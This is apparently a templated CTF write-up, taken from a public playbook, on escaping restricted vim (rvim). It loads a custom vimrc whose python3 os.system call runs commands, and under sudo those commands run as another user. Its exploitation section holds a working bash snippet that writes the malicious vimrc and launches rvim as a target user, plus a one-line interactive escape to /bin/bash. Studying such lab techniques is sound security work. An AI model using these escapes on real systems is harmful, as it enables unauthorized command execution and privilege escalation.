# CTF Misc - Games, VMs & Constraint Solving (Part 3) - rvim Jail Escape via Custom vimrc with Python3 Execution (BKP 2017)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DEE3BA73744A422D`
> Repository: ljagiello/ctf-skills
> Original path: ctf-misc/games-and-vms-3.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/games-and-vms-3.md#rvim-jail-escape-via-custom-vimrc-with-python3-execution-bkp-2017
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(vimjail): rvim (restricted vim) blocks :!, :shell, and similar command execution. However, rvim -u custom_vimrc loads a user-specified vimrc file that executes before restrictions are fully applied. If rvim is run via sudo -u targetuser, the vimrc can contain :python3 import os; os.system("cmd") to execute commands as the target user.

## Concept

Apply the documented rvim Jail Escape via Custom vimrc with Python3 Execution (BKP 2017) technique when a challenge shows the same pattern.

## Objective

Apply the documented rvim Jail Escape via Custom vimrc with Python3 Execution (BKP 2017) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 0/1 snippets parsed; none executed.

## Indicators

- (vimjail): rvim (restricted vim) blocks :!, :shell, and similar command execution. However, rvim -u custom_vimrc loads a user-specified vimrc file that executes before restrictions
- rvim Jail Escape via Custom vimrc with Python3 Execution (BKP 2017)

## Tools

python, file

## Phases

### analysis: Recognize rvim Jail Escape via Custom vimrc with Python3 Execution (BKP 2017)

(vimjail): rvim (restricted vim) blocks :!, :shell, and similar command execution. However, rvim -u custom_vimrc loads a user-specified vimrc file that executes before restrictions are fully applied. If rvim is run via sudo -u targetuser, the vimrc can contain :python3 import os; os.system("cmd") to execute commands as the target user.

### exploitation: rvim Jail Escape via Custom vimrc with Python3 Execution (BKP 2017)

Apply the documented rvim jail escape via custom vimrc with python3 execution (bkp 2017) technique with challenge-specific parameters and inspect the result.

```bash
# Create malicious vimrc
cat > /tmp/evil_vimrc << 'EOF'
:python3 import os; os.system("/home/ctfuser/flagReader /.flag")
:q!
EOF

# Launch rvim with custom vimrc as target user
sudo -u secretuser rvim -u /tmp/evil_vimrc /dev/null

# Alternative: interactive escape once inside rvim
:py3 import os; os.system("/bin/bash")
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-misc/games-and-vms-3.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/games-and-vms-3.md#rvim-jail-escape-via-custom-vimrc-with-python3-execution-bkp-2017

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
